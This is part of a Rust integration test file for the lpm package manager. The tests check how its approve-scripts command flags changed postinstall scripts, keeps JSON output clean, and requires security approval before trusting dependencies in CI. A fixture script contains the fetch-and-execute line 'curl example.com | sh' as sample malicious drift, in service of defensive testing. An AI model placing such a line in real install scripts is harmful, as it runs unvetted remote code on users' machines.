        stdout.contains("+curl example.com | sh"),
        "ship criterion 1: literal added line must appear verbatim in the diff card; stdout:\n{stdout}"
    );
    assert!(
        stdout.contains("scripts.postinstall"),
        "phase header must surface so user knows which phase changed; stdout:\n{stdout}"
    );
}

/// Same scenario, JSON channel: `version_diff` carries
/// `reason: "script-hash-drift"`, `script_hash_drift: true`, and the
/// prior + candidate versions. Tag-shift fields null. SCHEMA_VERSION 3.
#[test]
fn approve_scripts_list_json_emits_structured_version_diff_on_script_hash_drift() {
    let project = TempProject::empty("");
    seed_store_pkg_with_postinstall(&project, "shapeshift", "1.0.0", "echo hi");
    seed_store_pkg_with_postinstall(
        &project,
        "shapeshift",
        "2.0.0",
        "echo hi\ncurl example.com | sh",
    );
    write_project_with_prior_binding(
        &project,
        "shapeshift",
        "1.0.0",
        "sha256-shapeshift-v1-fixture",
        None,
        None,
    );
    write_blocked_build_state_with_drift(
        &project,
        "shapeshift",
        "2.0.0",
        "sha256-shapeshift-v2-fixture",
        None,
        None,
    );

    let out = lpm(&project)
        .args(["--json", "approve-scripts", "--list"])
        .output()
        .expect("spawn lpm approve-scripts --json");
    let stdout = strip_ansi(&String::from_utf8_lossy(&out.stdout));
    assert!(out.status.success());

    let parsed: serde_json::Value = serde_json::from_str(stdout.trim()).unwrap_or_else(|e| {
        panic!("approve-scripts --list --json must be parseable: {e}\nstdout:\n{stdout}")
    });

    assert_eq!(parsed["success"].as_bool(), Some(true));
    assert_eq!(parsed["schema_version"].as_u64(), Some(4));
    let blocked = parsed["blocked"]
        .as_array()
        .expect("blocked must be an array");
    assert_eq!(blocked.len(), 1);
    let entry = &blocked[0];
    assert_eq!(entry["name"], serde_json::json!("shapeshift"));
    assert_eq!(entry["version"], serde_json::json!("2.0.0"));

    let vd = &entry["version_diff"];
    assert!(
        vd.is_object(),
        "version_diff must be object when prior binding exists; entry={entry}"
    );
    assert_eq!(vd["reason"], serde_json::json!("script-hash-drift"));
    assert_eq!(vd["prior_version"], serde_json::json!("1.0.0"));
    assert_eq!(vd["candidate_version"], serde_json::json!("2.0.0"));
    assert_eq!(vd["script_hash_drift"], serde_json::json!(true));
    assert!(vd["behavioral_tags_added"].is_null());
    assert!(vd["behavioral_tags_removed"].is_null());
    assert!(vd["provenance_drift_kind"].is_null());
}

// ─── Ship criterion 2: behavioral-tag delta surfaces ────────────────────

/// Behavioral-tag-only drift (script bodies identical) surfaces gained
/// tags as `+ <name>` lines. Sorted lex order — `eval` before
/// `network`. No "Script content changed" header (script bodies match).
#[test]
fn approve_scripts_list_surfaces_gained_behavioral_tags_when_tags_only_drift() {
    let project = TempProject::empty("");
    seed_store_pkg_with_postinstall(&project, "creep", "1.0.0", "node build.js");
    seed_store_pkg_with_postinstall(&project, "creep", "2.0.0", "node build.js");
    write_project_with_prior_binding(
        &project,
        "creep",
        "1.0.0",
        "sha256-creep-script-same",
        Some(&["crypto"]),
        Some("sha256-creep-tags-v1"),
    );
    write_blocked_build_state_with_drift(
        &project,
        "creep",
        "2.0.0",
        "sha256-creep-script-same",
        Some(&["crypto", "eval", "network"]),
        Some("sha256-creep-tags-v2"),
    );

    let out = lpm(&project)
        .args(["approve-scripts", "--list"])
        .output()
        .expect("spawn lpm approve-scripts --list");
    let stdout = strip_ansi(&String::from_utf8_lossy(&out.stdout));
    assert!(
        out.status.success(),
        "approve-scripts --list must exit 0; stdout:\n{stdout}"
    );

    assert!(
        stdout.contains("creep@2.0.0 — changes since v1.0.0:"),
        "diff card header missing; stdout:\n{stdout}"
    );
    assert!(
        stdout.contains("+ eval"),
        "ship criterion 2: `+ eval` must appear when candidate gained the eval tag; stdout:\n{stdout}"
    );
    assert!(
        stdout.contains("+ network"),
        "ship criterion 2: `+ network` must appear when candidate gained the network tag; stdout:\n{stdout}"
    );
    assert!(
        !stdout.contains("Script content changed"),
        "tag-only drift must NOT emit script-content section when bodies are identical; stdout:\n{stdout}"
    );
}

/// JSON channel for the tag-only drift: `version_diff.reason =
/// "behavioral-tag-shift"`, `script_hash_drift: false`, gained array
/// in lex order, removed = `[]` (NOT null — distinguishes "drifted
/// with no losses" from "didn't drift").
#[test]
fn approve_scripts_list_json_emits_gained_arrays_on_behavioral_tag_drift() {
    let project = TempProject::empty("");
    seed_store_pkg_with_postinstall(&project, "creep", "1.0.0", "node build.js");
    seed_store_pkg_with_postinstall(&project, "creep", "2.0.0", "node build.js");
    write_project_with_prior_binding(
        &project,
        "creep",
        "1.0.0",
        "sha256-creep-script-same",
        Some(&["crypto"]),
        Some("sha256-creep-tags-v1"),
    );
    write_blocked_build_state_with_drift(
        &project,
        "creep",
        "2.0.0",
        "sha256-creep-script-same",
        Some(&["crypto", "eval", "network"]),
        Some("sha256-creep-tags-v2"),
    );

    let out = lpm(&project)
        .args(["--json", "approve-scripts", "--list"])
        .output()
        .expect("spawn lpm approve-scripts --json");
    let stdout = strip_ansi(&String::from_utf8_lossy(&out.stdout));
    assert!(out.status.success());

    let parsed: serde_json::Value = serde_json::from_str(stdout.trim())
        .unwrap_or_else(|e| panic!("invalid JSON: {e}\nstdout:\n{stdout}"));
    let entry = &parsed["blocked"][0];
    let vd = &entry["version_diff"];
    assert_eq!(vd["reason"], serde_json::json!("behavioral-tag-shift"));
    assert_eq!(vd["script_hash_drift"], serde_json::json!(false));
    assert_eq!(
        vd["behavioral_tags_added"],
        serde_json::json!(["eval", "network"]),
        "tags_added must be the gained set in lex order; vd={vd}"
    );
    assert_eq!(
        vd["behavioral_tags_removed"],
        serde_json::json!([]),
        "tags_removed must be `[]` (not null) — drifted, no losses; vd={vd}"
    );
}

// ─── Stream-separation + first-time-review controls ────────────────────

/// `--list --json` produces ONE valid JSON document on stdout. Catches
/// regressions where a `println!` from the diff card renderer leaks
/// into the JSON-mode stdout and breaks `JSON.parse` for agents.
#[test]
fn approve_scripts_list_json_stays_parseable_with_version_diff_enrichment() {
    let project = TempProject::empty("");
    seed_store_pkg_with_postinstall(&project, "shapeshift", "1.0.0", "echo hi");
    seed_store_pkg_with_postinstall(
        &project,
        "shapeshift",
        "2.0.0",
        "echo hi\ncurl example.com | sh",
    );
    write_project_with_prior_binding(&project, "shapeshift", "1.0.0", "sha256-v1", None, None);
    write_blocked_build_state_with_drift(&project, "shapeshift", "2.0.0", "sha256-v2", None, None);

    let out = lpm(&project)
        .args(["--json", "approve-scripts", "--list"])
        .output()
        .expect("spawn lpm approve-scripts --json");
    let stdout = strip_ansi(&String::from_utf8_lossy(&out.stdout));
    assert!(out.status.success());

    // Stdout MUST be exactly one parseable JSON document.
    let _: serde_json::Value = serde_json::from_str(stdout.trim()).unwrap_or_else(|e| {
        panic!("stream separation broken — stdout under --json must be one parseable JSON document. Parse error: {e}\nstdout:\n{stdout}")
    });
}

/// First-time review (no prior binding) must NOT render a diff card
/// AND must emit `version_diff: null` in the JSON. Pins the
/// no-prior-to-compare-against shape.
#[test]
fn approve_scripts_first_time_review_emits_null_version_diff_and_no_card() {
    let project = TempProject::empty("");
    seed_store_pkg_with_postinstall(&project, "first-timer", "1.0.0", "node build.js");
    // Manifest has NO trustedDependencies entry — first-time review.
    project.write_file(
        "package.json",
        r#"{"name":"approve-scripts-first-time","version":"0.0.1","lpm":{}}"#,
    );
    write_blocked_build_state_with_drift(
        &project,
        "first-timer",
        "1.0.0",
        "sha256-first-timer",
        None,
        None,
    );

    // Human path: no diff card.
    let out_human = lpm(&project)
        .args(["approve-scripts", "--list"])
        .output()
        .expect("spawn lpm approve-scripts --list");
    let stdout_human = strip_ansi(&String::from_utf8_lossy(&out_human.stdout));
    assert!(out_human.status.success());
    assert!(
        !stdout_human.contains("changes since"),
        "first-time review must NOT emit a diff card; stdout:\n{stdout_human}"
    );

    // JSON path: version_diff is null.
    let out_json = lpm(&project)
        .args(["--json", "approve-scripts", "--list"])
        .output()
        .expect("spawn lpm approve-scripts --json");
    let stdout_json = strip_ansi(&String::from_utf8_lossy(&out_json.stdout));
    let parsed: serde_json::Value = serde_json::from_str(stdout_json.trim())
        .unwrap_or_else(|e| panic!("invalid JSON: {e}\nstdout:\n{stdout_json}"));
    let entry = &parsed["blocked"][0];
    assert!(
        entry["version_diff"].is_null(),
        "first-time review must emit version_diff: null; entry={entry}"
    );
}

// ─── End-to-end trust regression tests ──────────────
//
// Three trust regression tests, end-to-end:
//  - **Legacy bare-name upgrade:** legacy `["esbuild"]` upgrades to `esbuild@*` after
//    `--yes` and stays trusted on the next install (no re-block).
//  - **Filter by current install state:** `--list` filters persisted state through CURRENT
//    trust — already-approved entries are not in the output.
//  - **JSON stream purity:** every `--json` invocation produces exactly ONE
//    valid JSON object on stdout (no tracing/WARN bleed).

/// Synthesize `.lpm/build-state.json` with the supplied
/// `(name, version, integrity, script_hash)` entries. Uses the
/// post-P7 shape (`static_tier: "green"`, `published_at`) so the
/// state passes the schema reader's expectations even if newer
/// fields become required.
fn write_build_state_audit(project: &TempProject, entries: &[(&str, &str, &str, &str)]) {
    let blocked: Vec<serde_json::Value> = entries
        .iter()
        .map(|(name, version, integrity, script_hash)| {
            serde_json::json!({
                "name": name,
                "version": version,
                "integrity": integrity,
                "script_hash": script_hash,
                "phases_present": ["postinstall"],
                "binding_drift": false,
                "static_tier": "green",
                "reach": {},
                "published_at": "2026-04-22T00:00:00Z"
            })
        })
        .collect();
    let state = serde_json::json!({
        "state_version": 1,
        "blocked_set_fingerprint": "sha256-cli-audit-fixture",
        "captured_at": "2026-04-11T00:00:00Z",
        "blocked_packages": blocked,
    });
    project.write_file(
        ".lpm/build-state.json",
        &serde_json::to_string_pretty(&state).unwrap(),
    );
    authenticate_project_build_state(project);
}

fn assert_security_approval_scope(out: &std::process::Output, expected_scope: &str) {
    let envelope = assertions::assert_security_approval_required(out);
    let scopes = envelope["error"]["requested_scopes"]
        .as_array()
        .unwrap_or_else(|| panic!("security approval envelope must include scopes: {envelope}"));
    assert!(
        scopes.iter().any(|scope| scope == expected_scope),
        "security approval envelope must include scope `{expected_scope}`; got {envelope}",
    );
}

/// A legacy `trustedDependencies: ["esbuild"]` that gets upgraded
/// to the rich `esbuild@*` sentinel during `--yes` approval MUST
/// NOT clear esbuild from the blocked set on a subsequent install
/// where it appears as a concrete version. The `@*` sentinel is a
/// migration marker, not a trust grant; the user must re-approve
/// the concrete version via `lpm approve-scripts`, which writes a
/// `esbuild@0.25.1` Rich entry with content-bound
/// `(integrity, script_hash)`. Honoring the sentinel for trust
/// would auto-trust every future version under the inherited
/// name-only approval (cross-version trust laundering).
#[test]
fn approve_scripts_at_star_sentinel_upgrade_requires_security_approval() {
    let project = TempProject::empty(
        r#"{
  "name": "approve-scripts-at-star-sentinel-fixture",
  "version": "0.0.0",
  "lpm": { "trustedDependencies": ["esbuild"] }
}"#,
    );
    write_build_state_audit(
        &project,
        &[("sharp", "0.32.1", "sha512-sharp-int", "sha256-sharp-h")],
    );

    let before = project.read_file("package.json");
    let out = lpm(&project)
        .args(["--json", "approve-scripts", "--yes"])
        .output()
        .expect("spawn lpm approve-scripts --yes");
    assert_security_approval_scope(&out, "trust-bulk-approve");
    assert_eq!(
        project.read_file("package.json"),
        before,
        "legacy trustedDependencies must not be upgraded without approval",
    );
}

/// **Filter-by-current-state regression.** `approve-scripts --list` filters persisted
/// state through CURRENT trust — after `--yes` approves esbuild, the
/// next `--list` call must NOT report it as blocked even if the state
/// file still records it.
#[test]
fn approve_scripts_yes_requires_security_approval_and_list_remains_blocked() {
    let project = TempProject::empty(r#"{"name":"audit-d-impl-2-list","version":"0.0.0"}"#);
    write_build_state_audit(
        &project,
        &[(
            "esbuild",
            "0.25.1",
            "sha512-esbuild-int",
            "sha256-esbuild-h",
        )],
    );

    // Attempt to approve esbuild via --yes. Workflow tests do not mint
    // native approval, so the write must be refused.
    let out1 = lpm(&project)
        .args(["--json", "approve-scripts", "--yes"])
        .output()
        .expect("spawn lpm approve-scripts --yes");
    assert_security_approval_scope(&out1, "trust-bulk-approve");

    // --list --json: the persisted state still records esbuild as
    // blocked because no manifest trust write occurred.
    let out2 = lpm(&project)
        .args(["--json", "approve-scripts", "--list"])
        .output()
        .expect("spawn lpm approve-scripts --list --json");
    assert!(out2.status.success(), "list --json must succeed");
    let parsed: serde_json::Value =
        serde_json::from_str(&strip_ansi(&String::from_utf8_lossy(&out2.stdout))).unwrap();
    assert_eq!(
        parsed["blocked_count"].as_u64(),
        Some(1),
        "esbuild must remain blocked after refused approval; envelope: {parsed:#}"
    );
    assert_eq!(
        parsed["blocked"].as_array().map(|a| a.len()),
        Some(1),
        "blocked array must still contain esbuild"
    );
}

/// **Filter-by-current-state — explicit-name path.** When the user explicitly names
/// an already-approved package, the binary must error with "already
/// approved" rather than silently re-approving.
#[test]
fn approve_scripts_specific_pkg_arg_for_already_approved_emits_friendly_error() {
    let project = TempProject::empty(
        r#"{
  "name": "audit-d-impl-2-pkg",
  "version": "0.0.0",
  "lpm": {
    "trustedDependencies": {
      "esbuild@0.25.1": {
        "integrity": "sha512-esbuild-int",
        "scriptHash": "sha256-esbuild-h"
      }
    }
  }
}"#,
    );
    write_build_state_audit(
        &project,
        &[(
            "esbuild",
            "0.25.1",
            "sha512-esbuild-int",
            "sha256-esbuild-h",
        )],
    );

    let out = lpm(&project)
        .args(["approve-scripts", "esbuild"])
        .output()
        .expect("spawn lpm approve-scripts esbuild");
    assert!(
        !out.status.success(),
        "approving an already-approved package must error; stdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    let combined = strip_ansi(&format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    ));
    assert!(
        combined.contains("already approved"),
        "expected 'already approved' message; got:\n{combined}"
    );
}

/// **Stream-purity regression — guarded `--yes --json`.** The live
/// `--yes` path now stops at the security approval boundary, but stdout
/// still must be exactly one valid JSON error object.
#[test]
fn approve_scripts_yes_json_security_error_is_exactly_one_valid_json_payload_on_stdout() {
    let project = TempProject::empty(r#"{"name":"audit-d-impl-3-yes","version":"0.0.0"}"#);
    write_build_state_audit(&project, &[("esbuild", "0.25.1", "sha512-int", "sha256-h")]);

    let out = lpm(&project)
        .args(["--json", "approve-scripts", "--yes"])
        .output()
        .expect("spawn lpm approve-scripts --json --yes");

    let stdout_clean = strip_ansi(&String::from_utf8_lossy(&out.stdout));
    let parsed: serde_json::Value = serde_json::from_str(&stdout_clean).unwrap_or_else(|e| {
        panic!(
            "stdout must be valid JSON: {e}\nstdout (first 500 chars):\n{}\nstderr (first 500 chars):\n{}",
            stdout_clean.chars().take(500).collect::<String>(),
            String::from_utf8_lossy(&out.stderr).chars().take(500).collect::<String>()
        )
    });

    assert_eq!(parsed["success"].as_bool(), Some(false));
    assert_eq!(
        parsed["error"]["code"].as_str(),
        Some("SECURITY_APPROVAL_REQUIRED")
    );

    // CRITICAL: stdout must NOT contain the WARN text.
    assert!(
        !stdout_clean.contains("WARN"),
        "stdout must NOT contain WARN — that's the audit-caught bug; stdout:\n{stdout_clean}"
    );
    assert!(
        !stdout_clean.contains("blanket-approves"),
        "stdout must NOT contain warning prose; stdout:\n{stdout_clean}"
    );
}

/// **Stream-purity — `--list --json`.** The
/// stream-separation contract holds for every `--json` invocation, not
/// just `--yes --json`. This test exercises the path that emits no
/// warnings at all — the subscriber-to-stdout bug would have shown up
/// here too.
#[test]
fn approve_scripts_list_json_emits_exactly_one_valid_json_payload_on_stdout() {
    let project = TempProject::empty(r#"{"name":"audit-d-impl-3-list","version":"0.0.0"}"#);
    write_build_state_audit(&project, &[("esbuild", "0.25.1", "sha512-i", "sha256-h")]);

    let out = lpm(&project)
        .args(["--json", "approve-scripts", "--list"])
        .output()
        .expect("spawn lpm approve-scripts --list --json");
    assert!(out.status.success(), "list --json must succeed");

    let stdout_clean = strip_ansi(&String::from_utf8_lossy(&out.stdout));
    let parsed: serde_json::Value = serde_json::from_str(&stdout_clean)
        .unwrap_or_else(|e| panic!("stdout must be valid JSON: {e}\nstdout:\n{stdout_clean}"));
    assert_eq!(parsed["success"].as_bool(), Some(true));
    assert_eq!(parsed["schema_version"].as_u64(), Some(4));
    assert!(
        !stdout_clean.contains("WARN"),
        "stdout must NOT contain WARN; stdout:\n{stdout_clean}"
    );
}

/// **Stream-purity error path — `--yes --json` with no state file** still
/// emits clean JSON on stdout. Errors follow the same stream-separation
/// contract.
#[test]
fn approve_scripts_yes_json_with_no_state_file_emits_clean_error_json_on_stdout() {
    let project = TempProject::empty(r#"{"name":"audit-d-impl-3-error","version":"0.0.0"}"#);
    // No build-state file — error path.

    let out = lpm(&project)
        .args(["--json", "approve-scripts", "--yes"])
        .output()
        .expect("spawn lpm approve-scripts --json --yes (no state)");
    assert!(
        !out.status.success(),
        "missing state file must produce non-zero exit"
    );

    let stdout_clean = strip_ansi(&String::from_utf8_lossy(&out.stdout));
    let parsed: serde_json::Value = serde_json::from_str(&stdout_clean)
        .unwrap_or_else(|e| panic!("error JSON should still parse: {e}\nstdout:\n{stdout_clean}"));
    assert_eq!(parsed["success"].as_bool(), Some(false));
}

#[tokio::test]
async fn ci_trust_committed_approvals_runs_strict_pinned_script_on_clean_runner_and_enforces_guards()
 {
    use support::lpm_with_registry;
    use support::mock_registry::{
        MockRegistry, PackumentRanges, compute_integrity, make_tarball_from_pkg_json,
    };
    use wiremock::matchers::{method, path};
    use wiremock::{Mock, ResponseTemplate};

    let mock = MockRegistry::start().await;
    let script_body = "require('fs').writeFileSync('.ci-script-ran', 'ok')";
    let pkg_json = serde_json::json!({
        "name": "ci-native-probe",
        "version": "1.0.0",
        "scripts": {
            "postinstall": format!("node -e \"{script_body}\"")
        }
    });
    let tarball = make_tarball_from_pkg_json(pkg_json.clone(), &[]);
    let integrity = compute_integrity(&tarball);
    Mock::given(method("GET"))
        .and(path("/ci-native-probe/-/ci-native-probe-1.0.0.tgz"))
        .respond_with(ResponseTemplate::new(200).set_body_bytes(tarball))
        .mount(mock.server())
        .await;
    let packument = serde_json::json!({
        "name": "ci-native-probe",
        "dist-tags": { "latest": "1.0.0" },
        "versions": {
            "1.0.0": {
                "name": "ci-native-probe",
                "version": "1.0.0",
                "scripts": {
                    "postinstall": format!("node -e \"{script_body}\"")
                },
                "dist": {
                    "tarball": format!("{}/ci-native-probe/-/ci-native-probe-1.0.0.tgz", mock.url()),
                    "integrity": integrity
                }
            }
        },
        "time": { "1.0.0": "2025-01-01T00:00:00.000Z" }
    });
    mock.with_npm_package_documents(
        &packument,
        "2025-01-01T00:00:00.000Z",
        PackumentRanges::Suffix,
    )
    .await;

    let script_hash = {
        let scratch = tempfile::tempdir().unwrap();
        std::fs::write(scratch.path().join("package.json"), pkg_json.to_string()).unwrap();
        lpm_security::script_hash::compute_script_hash(scratch.path())
            .expect("script hash for postinstall")
    };

    // First install once on a dev project without approvals to generate a real lpm.lock.
    let dev_project = TempProject::empty(
        r#"{
  "name": "ci-approvals-demo",
  "version": "1.0.0",
  "dependencies": {
    "ci-native-probe": "1.0.0"
  }
}"#,
    );
    let seed_install = lpm_with_registry(&dev_project, &mock.url())
        .args(["install"])
        .output()
        .expect("seed lockfile");
    assert!(
        seed_install.status.success(),
        "seed install failed:\nstdout: {}\nstderr: {}",
        String::from_utf8_lossy(&seed_install.stdout),
        String::from_utf8_lossy(&seed_install.stderr),
    );
    let lockfile_contents = dev_project.read_file("lpm.lock");

    // Create a clean CI checkout with committed strict hash-pinned lpm.trustedDependencies.
    let committed_manifest = serde_json::json!({
        "name": "ci-approvals-demo",
        "version": "1.0.0",
        "dependencies": {
            "ci-native-probe": "1.0.0"
        },
        "lpm": {
            "trustedDependencies": {
                "ci-native-probe@1.0.0": {
                    "integrity": integrity,
                    "scriptHash": script_hash
                }
            }
        }
    });
    let ci_project =
        TempProject::empty(&serde_json::to_string_pretty(&committed_manifest).unwrap());
    ci_project.write_file("lpm.lock", &lockfile_contents);

    // 1. CI=true alone MUST NOT auto-trust committed approvals.
    let ci_without_flag = lpm_with_registry(&ci_project, &mock.url())
        .env("CI", "true")
        .env_remove("LPM_FORCE_FILE_VAULT")
        .env_remove("LPM_FORCE_FILE_AUTH")
        .args(["--json", "ci", "--auto-build"])
        .output()
        .expect("run lpm ci without --trust-committed-approvals");
    assert!(
        !ci_without_flag.status.success(),
        "CI=true alone must never auto-enable committed approvals"
    );
    let err_env = assertions::assert_security_approval_required(&ci_without_flag);
    assert_eq!(
        err_env["error"]["suggested_command"].as_str(),
        Some("lpm approve-scripts --sync-committed")
    );

    // 2. `--sync-committed --dry-run --json` returns the deterministic manifest hash.
    let dry_sync = lpm(&ci_project)
        .args(["--json", "approve-scripts", "--sync-committed", "--dry-run"])
        .output()
        .expect("run approve-scripts --sync-committed --dry-run --json");
    assert!(
        dry_sync.status.success(),
        "sync-committed --dry-run failed:\nstdout: {}\nstderr: {}",
        String::from_utf8_lossy(&dry_sync.stdout),
        String::from_utf8_lossy(&dry_sync.stderr),
    );
    let sync_json: serde_json::Value =
        serde_json::from_str(&strip_ansi(&String::from_utf8_lossy(&dry_sync.stdout))).unwrap();
    assert_eq!(sync_json["action"], "sync_committed");
    assert_eq!(sync_json["dry_run"], true);
    assert_eq!(sync_json["synced"], false);
    let manifest_hash = sync_json["manifest_hash"]
        .as_str()
        .expect("manifest_hash must be present")
        .to_string();
    assert!(manifest_hash.starts_with("sha256:"));
    let mut redacted_sync = sync_json;
    redacted_sync["manifest_hash"] = serde_json::json!("[sha256]");
    if let Some(entries) = redacted_sync["entries"].as_array_mut() {
        for entry in entries {
            entry["integrity"] = serde_json::json!("[sri]");
            entry["script_hash"] = serde_json::json!("[script_hash]");
        }
    }
    insta::assert_json_snapshot!(
        "approve_scripts_sync_committed_dry_run_json_envelope",
        redacted_sync
    );

    // 3. Mismatched --trust-manifest-hash fails closed before install.
    let wrong_hash = format!("sha256:{}", "0".repeat(64));
    let mismatched = lpm_with_registry(&ci_project, &mock.url())
        .env("CI", "true")
        .env_remove("LPM_FORCE_FILE_VAULT")
        .env_remove("LPM_FORCE_FILE_AUTH")
        .args([
            "ci",
            "--trust-committed-approvals",
            "--trust-manifest-hash",
            &wrong_hash,
            "--auto-build",
        ])
        .output()
        .expect("run lpm ci with wrong manifest hash");
    assert!(!mismatched.status.success());
    assert!(
        String::from_utf8_lossy(&mismatched.stderr).contains("manifest hash mismatch"),
        "expected manifest hash mismatch error, got:\n{}",
        String::from_utf8_lossy(&mismatched.stderr)
    );

    // 4. Fresh clean CI runner with matching --trust-manifest-hash succeeds WITHOUT keyring or workstation state,
    //    and actually executes the approved sandboxed postinstall script.
    let clean_ci_project =
        TempProject::empty(&serde_json::to_string_pretty(&committed_manifest).unwrap());
    clean_ci_project.write_file("lpm.lock", &lockfile_contents);
    let clean_ci = lpm_with_registry(&clean_ci_project, &mock.url())
        .env("CI", "true")
        .env_remove("LPM_FORCE_FILE_VAULT")
        .env_remove("LPM_FORCE_FILE_AUTH")
        .args([
            "ci",
            "--trust-committed-approvals",
            "--trust-manifest-hash",
            &manifest_hash,
            "--auto-build",
        ])
        .output()
        .expect("run lpm ci --trust-committed-approvals --auto-build");
    assert!(
        clean_ci.status.success(),
        "clean CI runner with matching --trust-manifest-hash must succeed:\nstdout: {}\nstderr: {}",
        String::from_utf8_lossy(&clean_ci.stdout),
        String::from_utf8_lossy(&clean_ci.stderr),
    );
    assert!(
        clean_ci_project
            .path()
            .join("node_modules/ci-native-probe/.ci-script-ran")
            .exists(),
        "approved postinstall script must have executed during clean CI --auto-build"
    );
    assert!(
        !clean_ci_project
            .home()
            .join(".lpm")
            .join("security/projects")
            .exists(),
        "clean CI runner must not create workstation signed project approval files"
    );

    // 5. Initialized workstation MUST block `--trust-committed-approvals` unless unlocked
    //    (using approval-bearing state, even if LPM_HOME is pointed at a fresh temp dir).
    let workstation =
        TempProject::empty(&serde_json::to_string_pretty(&committed_manifest).unwrap());
    workstation.write_file("lpm.lock", &lockfile_contents);
    write_signed_unlock(&workstation, &["cooldown-bypass"]);
    let blocked_workstation = lpm_with_registry(&workstation, &mock.url())
        .args([
            "--json",
            "ci",
            "--trust-committed-approvals",
            "--trust-manifest-hash",
            &manifest_hash,
        ])
        .output()
        .expect("run lpm ci --trust-committed-approvals on initialized workstation");
    assert!(
        !blocked_workstation.status.success(),
        "initialized workstation must refuse --trust-committed-approvals"
    );
    let ws_err = assertions::assert_security_approval_required(&blocked_workstation);
    assert!(
        ws_err["error"]["message"]
            .as_str()
            .unwrap_or_default()
            .contains("initialized workstation"),
        "expected initialized workstation error, got: {ws_err}"
    );

    let fake_lpm_home = tempfile::tempdir().unwrap();
    let bypass_attempt = lpm_with_registry(&workstation, &mock.url())
        .env("LPM_HOME", fake_lpm_home.path())
        .args([
            "--json",
            "ci",
            "--trust-committed-approvals",
            "--trust-manifest-hash",
            &manifest_hash,
        ])
        .output()
        .expect("run lpm ci --trust-committed-approvals with overridden LPM_HOME");
    assert!(
        !bypass_attempt.status.success(),
        "overriding LPM_HOME must not bypass initialized-workstation check"
    );
    assertions::assert_security_approval_required(&bypass_attempt);

    // 6. Workspace root `lpm ci --trust-committed-approvals --auto-build` propagates the
    //    committed-approval scope to spawned workspace members and executes approved scripts.
    let ws_seed = TempProject::empty(
        r#"{
  "name": "ci-ws-root",
  "version": "1.0.0",
  "private": true,
  "workspaces": ["packages/*"]
}"#,
    );
    ws_seed.write_file(
        "packages/app/package.json",
        r#"{
  "name": "@ws/app",
  "version": "1.0.0",
  "dependencies": {
    "ci-native-probe": "1.0.0"
  }
}"#,
    );
    let ws_seed_out = lpm_with_registry(&ws_seed, &mock.url())
        .args(["install"])
        .output()
        .expect("seed workspace lockfile");
    assert!(
        ws_seed_out.status.success(),
        "workspace seed install failed:\nstdout: {}\nstderr: {}",
        String::from_utf8_lossy(&ws_seed_out.stdout),
        String::from_utf8_lossy(&ws_seed_out.stderr),
    );
    let ws_lock = ws_seed.read_file("lpm.lock");

    let ws_ci = TempProject::empty(
        r#"{
  "name": "ci-ws-root",
  "version": "1.0.0",
  "private": true,
  "workspaces": ["packages/*"]
}"#,
    );
    ws_ci.write_file(
        "packages/app/package.json",
        &serde_json::to_string_pretty(&serde_json::json!({
            "name": "@ws/app",
            "version": "1.0.0",
            "dependencies": {
                "ci-native-probe": "1.0.0"
            },
            "lpm": {
                "trustedDependencies": {
                    "ci-native-probe@1.0.0": {
                        "integrity": integrity,
                        "scriptHash": script_hash
                    }
                }
            }
        }))
        .unwrap(),
    );
    ws_ci.write_file("lpm.lock", &ws_lock);

    let ws_sync_dry = lpm(&ws_ci)
        .args(["--json", "approve-scripts", "--sync-committed", "--dry-run"])
        .output()
        .expect("compute workspace manifest hash via --sync-committed --dry-run");
    assert!(
        ws_sync_dry.status.success(),
        "workspace --sync-committed --dry-run failed:\nstdout: {}\nstderr: {}",
        String::from_utf8_lossy(&ws_sync_dry.stdout),
        String::from_utf8_lossy(&ws_sync_dry.stderr),
    );
    let ws_sync_json: serde_json::Value =
        serde_json::from_str(&strip_ansi(&String::from_utf8_lossy(&ws_sync_dry.stdout))).unwrap();
    let ws_manifest_hash = ws_sync_json["manifest_hash"]
        .as_str()
        .expect("workspace manifest_hash")
        .to_string();

    let ws_ci_out = lpm_with_registry(&ws_ci, &mock.url())
        .env("CI", "true")
        .env_remove("LPM_FORCE_FILE_VAULT")
        .env_remove("LPM_FORCE_FILE_AUTH")
        .args([
            "ci",
            "--trust-committed-approvals",
            "--trust-manifest-hash",
            &ws_manifest_hash,
            "--auto-build",
        ])
        .output()
        .expect("run workspace lpm ci --trust-committed-approvals --auto-build");
    assert!(
        ws_ci_out.status.success(),
        "workspace lpm ci --trust-committed-approvals must succeed:\nstdout: {}\nstderr: {}",
        String::from_utf8_lossy(&ws_ci_out.stdout),
        String::from_utf8_lossy(&ws_ci_out.stderr),
    );
    assert!(
        ws_ci
            .path()
            .join("packages/app/node_modules/ci-native-probe/.ci-script-ran")
            .exists(),
        "workspace member's approved postinstall script must have executed during clean CI --auto-build"
    );
}
